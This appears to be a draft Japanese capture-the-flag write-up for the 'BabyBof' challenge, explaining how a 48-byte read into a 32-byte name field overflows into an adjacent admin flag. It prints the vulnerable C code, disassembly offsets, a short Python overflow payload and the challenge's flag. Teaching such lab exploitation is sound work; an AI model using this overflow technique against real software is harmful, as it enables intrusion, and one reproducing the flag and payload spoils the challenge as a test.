---
title: "隣の変数を書き換えるスタックのあふれ｜BSides Algiers 2k26 BabyBof writeup"
slug: bsides-2k26-baby-bof
date: 2026-12-19
kind: writeup
field: security
summary: "32 バイトの name に 48 バイト読み込む、スタックのあふれの入門問題。戻り先には触らず、すぐ隣にある変数 admin を 0 以外に書き換えて win() を呼ばせるまでの記録。"
comment: "戻り先まで行かなくても、隣の変数を書き換えるだけで勝てる。あふれの入門としていちばん素直な形だと思う。"
draft: true
status: "⏳ 2027/01/26 公開予定"
queue: 43
---

BSides Algiers 2k26 CTF の warmup / pwn の問題「BabyBof」の writeup。スタックのあふれで、戻り先ではなく隣の変数を書き換える。

> Only admins get the flag. Tell me your name.

- 接続先: `nc warmup-baby-bof.challenges.bsides.shellmates.club 12002`
- 配布物: `chall`（x86-64 ELF、PIE あり）・`main.c`・`Dockerfile`
- フラグ: `shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}`

## 最初に見たもの

```c
struct user {
    char name[32];
    int admin;
};

int main(void) {
    ...
    struct user u = {0};

    printf("Name: ");
    read(0, u.name, 48);        // 32 バイトの name に 48 バイト読む

    if (u.admin)
        win();                  // flag.txt を出す
    puts("Admins only.");
    return 0;
}
```

ビルドは `gcc -fno-stack-protector main.c -o chall`。カナリアはないが、PIE（番地のランダム化）は有効。

## 穴

`name[32]` のすぐ後ろに `admin` があり、`read` は 48 バイトまで読む。16 バイトはみ出すので `admin` を書ける。`admin` が 0 以外なら `win()` が呼ばれる。

## 攻め方

1. 構造体の中の配置を逆アセンブルで確かめる。

   ```
   1323: leaq  -0x30(%rbp), %rax     ← u.name は rbp-0x30
   1327: movl  $0x30, %edx
   ...
   1339: movl  -0x10(%rbp), %eax     ← u.admin は rbp-0x10
   133c: testl %eax, %eax
   133e: je    ...
   1340: callq win
   ```

   `name` と `admin` の距離は 0x30 − 0x10 = **32 バイト**。間に詰め物はない。

2. `A` を 32 個のあとに、0 以外の 4 バイトを送る。

   ```python
   payload = b"A" * 32 + b"\x01\x00\x00\x00"
   ```

3. `if (u.admin)` が成り立ち、`win()` がフラグを出す。

戻り先は触らないので、PIE が有効でも関係ない。

## 実行結果

```
Name: shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}
```

## 学び

- あふれで狙うのは戻り先だけではない。隣の変数を書き換えるだけで済む問題は、番地を知る必要がないぶん簡単。
- BabyRet2Win と同じく、距離はソースの数字ではなく逆アセンブルで確かめる。

## 補足: 接続先の調べ方

配布の zip には接続先が入っていなかった。`dig` でホスト名を引くと、どんな名前でも同じ IP が返る（ワイルドカード）ので、名前の当て推量では決まらない。大会のページ（CTFd）の問題情報から `nc warmup-baby-bof… 12002` を得た。ポートを総当たりで探すのは、大会の決まりに触れやすいのでしない。
